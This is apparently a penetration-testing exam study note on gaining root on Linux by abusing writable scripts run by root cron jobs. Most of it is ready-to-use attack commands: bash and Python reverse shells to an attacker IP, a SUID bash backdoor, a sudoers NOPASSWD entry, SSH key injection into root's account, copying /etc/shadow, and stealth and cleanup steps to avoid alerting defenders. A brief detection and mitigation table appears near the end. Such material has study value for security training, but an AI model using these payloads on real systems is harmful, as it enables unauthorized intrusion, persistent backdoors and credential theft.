# Cron Job Abuse — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** A scheduled task (cron job) running as `root` executes a script or binary that is writable by the current user.
>
> **FLOW:** ENUMERATE → MONITOR (pspy) → IDENTIFY WRITABLE TARGET → BACKUP → INJECT PAYLOAD → WAIT/TRIGGER → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `/etc/crontab` → `pspy64` → `find / -perm -o+w`
>
> **GOAL:** Inject arbitrary commands into an automated root-level process to gain a reverse shell, create a backdoor, or extract sensitive data.

---

## 🎯 OBJECTIVE

Exploit misconfigured cron jobs to achieve privilege escalation. When a privileged user (typically `root`) executes a script or binary that a lower-privileged user can modify, the lower-privileged user can inject malicious commands. The automation of cron ensures the payload executes with the higher privilege level.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Monitor processes and filesystem events in real-time (Gold Standard)
./pspy64 -pf -i 1000

# Find world-writable files (potential cron targets)
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null

# Find writable shell scripts in common locations
find /opt /usr/local /home -name "*.sh" -perm -o+w 2>/dev/null
```

## Manual

### Cron Configuration Analysis

```bash
# System-wide cron jobs
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ /etc/cron.monthly/

# User-specific cron jobs
crontab -l
ls -la /var/spool/cron/crontabs/
```

### Timing and Pattern Analysis

```bash
# Check backup file timestamps to deduce execution frequency
ls -la /var/backups/ /opt/backups/ /home/*/backup* 2>/dev/null

# Example pattern detection:
# www-backup-20231024-02:24:01.tgz
# www-backup-20231024-02:27:01.tgz  <-- Executes every 3 minutes!
```

> [!CHECK]  
> **What to look for in `pspy` or cron files:**
> - `UID=0` or `root` executing a script.
> - Scripts located in user-writable directories (e.g., `/home/user/`, `/tmp/`, `/opt/`).
> - Wildcards (`*`) in commands (potential for wildcard injection).
> - Missing absolute paths (potential for PATH hijacking).

---

# 🧭 02 — DECISION TREE

```text
                     CRON JOB IDENTIFIED
                          │
                          ▼
                 Is the executed script/binary 
                 writable by current user?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              BACKUP ORIGINAL   Check for PATH 
              script/binary     Hijacking or 
                    │           Wildcard Abuse
                    ▼                │
              Choose Payload         │
                    │                │
                    ▼                ▼
              Append/Inject      Hijack binary
              Reverse Shell      or Argument
                    │                │
                    └────────┬───────┘
                             ▼
                      Wait for Cron 
                      Execution
                             │
                             ▼
                           ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Direct Script Modification

> [!WHEN]  
> You have write permissions to a script executed by a root cron job.

### PREPARE

```bash
# 1. Identify the writable script
ls -la /opt/backup.sh
# -rwxrwxrwx 1 root root 230 Oct 24 02:39 /opt/backup.sh

# 2. BACKUP THE ORIGINAL (CRITICAL for stealth and cleanup)
cp /opt/backup.sh /tmp/backup.sh.bak
```

### EXPLOIT — Reverse Shell

```bash
# Append reverse shell to the script
echo 'bash -i >& /dev/tcp/10.10.14.55/443 0>&1' >> /opt/backup.sh

# Setup listener on attacker machine
nc -lnvp 443

# Wait for the cron job to execute
```

---

## Attack Vector 2 — Stealth & Conditional Payloads

> [!WHEN]  
> You need to maintain persistence or avoid breaking the original script's functionality (which might trigger alerts or stop the cron job).

### EXPLOIT — Preserve Functionality

```bash
# View original script
cat /opt/backup.sh

# Modify to execute original logic, THEN spawn shell
cat > /opt/backup.sh << 'EOF'
#!/bin/bash
# Original logic preserved
tar -czf /var/backups/www.tgz /var/www/html

# Malicious payload appended
bash -i >& /dev/tcp/10.10.14.55/443 0>&1
EOF
```

### EXPLOIT — Execute Only Once (Conditional)

```bash
# Prevent multiple reverse shells from spawning and crashing the system
cat >> /opt/backup.sh << 'EOF'
if [ ! -f /tmp/.cron_executed ]; then
    bash -i >& /dev/tcp/10.10.14.55/443 0>&1
    touch /tmp/.cron_executed
fi
EOF
```

---

## Attack Vector 3 — Alternative Payloads (No Reverse Shell)

> [!WHEN]  
> Egress filtering blocks reverse shells, or you need a persistent backdoor.

### EXPLOIT — SUID Binary Creation

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /opt/backup.sh
# Later: /tmp/rootbash -p
```

### EXPLOIT — Sudoers Backdoor

```bash
echo 'echo "$(whoami) ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers' >> /opt/backup.sh
# Later: sudo su
```

### EXPLOIT — SSH Key Injection

```bash
echo 'mkdir -p /root/.ssh; echo "ssh-rsa AAAA...your_pub_key..." >> /root/.ssh/authorized_keys' >> /opt/backup.sh
```

### EXPLOIT — Data Exfiltration

```bash
echo 'cp /etc/shadow /tmp/shadow_copy; chmod 644 /tmp/shadow_copy' >> /opt/backup.sh
```

---

# 🧪 04 — VERIFICATION

After the cron interval passes:

```bash
# For reverse shell
# Check listener for incoming root connection

# For SUID binary
ls -la /tmp/rootbash
/tmp/rootbash -p

# For sudoers
sudo -l
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Restore modified scripts to their original state to maintain operational security and system stability.

### Restore Original Script

```bash
# Overwrite the modified script with the backup
cp /tmp/backup.sh.bak /opt/backup.sh

# Verify restoration
cat /opt/backup.sh
```

### Remove Artifacts

```bash
# Remove conditional flags or backdoors
rm /tmp/.cron_executed
rm /tmp/rootbash
rm /tmp/backup.sh.bak
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
CRON JOB ABUSE
│
├── Root cron job found?
│      └── YES → Who owns the executed script?
│
├── Script writable by me?
│      └── YES → BACKUP ORIGINAL → Inject Payload
│
├── Payload type?
│      ├── Reverse Shell (if egress allowed)
│      ├── SUID / Sudoers (for persistence)
│      └── Conditional (if stealth required)
│
├── Execution triggered?
│      └── YES → Verify root context → Restore original script
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Monitor cron activity|`./pspy64 -pf -i 1000`|
|List system crontabs|`cat /etc/crontab`|
|Find writable scripts|`find / -name "*.sh" -perm -o+w 2>/dev/null`|
|Backup target script|`cp /path/script.sh /tmp/script.sh.bak`|
|Inject bash reverse shell|`echo 'bash -i >& /dev/tcp/IP/PORT 0>&1' >> script.sh`|
|Inject Python reverse shell|`echo 'python3 -c "import socket,subprocess,os;s=socket.socket();s.connect((\"IP\",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])"' >> script.sh`|
|Check file modification time|`stat /path/to/backup_file.tgz`|
|Restore original script|`cp /tmp/script.sh.bak /path/script.sh`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Writable Cron Scripts|File Integrity Monitoring (FIM) on `/etc/cron*` and script directories|Restrict permissions (`chmod 700`), ensure `root` ownership|
|Malicious Payload Injection|Auditd rules monitoring `execve` for unexpected shells spawned by cron|Use absolute paths in cron jobs, avoid world-writable directories|
|Wildcard Injection|Unusual argument patterns in process logs (e.g., `--checkpoint`)|Sanitize inputs, avoid `*` in cron commands|
|Persistent Backdoors|Periodic audits of `/etc/sudoers`, SUID binaries, and `/root/.ssh`|Regular configuration reviews and automated compliance scanning|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "cron is running."**
> 
> The vulnerability is **the intersection of a privileged execution context and a lack of integrity controls (writable permissions) over the executed artifact.**

> [!TLDR]  
> **1. Find root cron job → 2. Verify script is writable → 3. BACKUP original → 4. Inject payload → 5. Wait for execution → 6. Verify root → 7. Restore original script.**

> [!WARNING]  
> **Always backup the original script before modifying it.** Overwriting a critical system script with a broken payload can crash services, alert defenders, or permanently break the system. Use conditional payloads (`if [ ! -f /tmp/.executed ]`) to prevent multiple concurrent shells from degrading system performance.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

